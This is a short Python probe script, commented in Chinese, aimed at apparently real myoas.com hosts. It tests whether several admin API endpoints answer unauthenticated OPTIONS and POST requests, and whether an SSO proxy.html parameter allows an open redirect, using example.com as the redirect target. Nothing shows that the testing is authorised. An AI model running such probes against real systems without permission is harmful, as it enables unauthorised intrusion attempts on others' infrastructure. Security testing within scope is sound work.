# -*- coding: utf-8 -*-
"""1) isp admin 405 端点 OPTIONS/POST 验证是否免认证; 2) itsm proxy.html open redirect 验证"""
import httpx, sys, re
sys.stdout.reconfigure(encoding='utf-8', errors='replace')
HEAD = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/125.0"}

with httpx.Client(verify=False, follow_redirects=False, timeout=12, trust_env=False, headers=HEAD) as c:
    print("### isp admin 405 端点方法探测（OPTIONS + POST 空 JSON）")
    for path in ["/api/v1/admin/user/upm", "/api/v1/admin/enum/child/", "/api/v1/admin/permission/link", "/api/v1/admin/log/excel", "/api/v1/admin/tenant/user/tenantweb/tenant"]:
        try:
            o = c.request("OPTIONS", "https://isp.myoas.com"+path)
            print("[OPTIONS %-50s] %d allow=%s" % (path, o.status_code, o.headers.get("allow","")))
        except Exception as e:
            print("[OPTIONS %-50s] ERR %s" % (path, type(e).__name__))
        try:
            p = c.post("https://isp.myoas.com"+path, content=b"{}", headers={"Content-Type":"application/json"})
            ct = p.headers.get("content-type","")
            print("[POST    %-50s] %d ct=%s body=%s" % (path, p.status_code, ct[:25], p.text[:180].replace("\n"," ")))
        except Exception as e:
            print("[POST    %-50s] ERR %s" % (path, type(e).__name__))

    print("\n### itsm.myoas.com SSO proxy.html 验证")
    # 1) 探测 itsm 根
    try:
        r = c.get("https://itsm.myoas.com/", follow_redirects=False)
        print("[itsm /] %d ct=%s len=%d loc=%s" % (r.status_code, r.headers.get("content-type","")[:25], len(r.content), r.headers.get("location","")[:80]))
    except Exception as e:
        print("[itsm /] ERR %s" % type(e).__name__)
    # 2) proxy.html open redirect: 无害目标 https://example.com
    u = "https://itsm.myoas.com/douc/api/v1/sso/source/proxy.html?restapi=https%3A%2F%2Fexample.com%2F"
    try:
        r = c.get(u, follow_redirects=False)
        print("[proxy.html?restapi=example.com] %d ct=%s len=%d loc=%s" % (r.status_code, r.headers.get("content-type","")[:25], len(r.content), r.headers.get("location","")[:100]))
        print("body:", r.text[:200].replace("\n"," "))
    except Exception as e:
        print("[proxy.html] ERR %s" % type(e).__name__)
    # 3) 若 302 跳转则跟随看看到底去哪
    try:
        r = c.get(u, follow_redirects=True)
        print("[follow] final=%s status=%d len=%d" % (str(r.url)[:110], r.status_code, len(r.content)))
    except Exception as e:
        print("[follow] ERR %s" % type(e).__name__)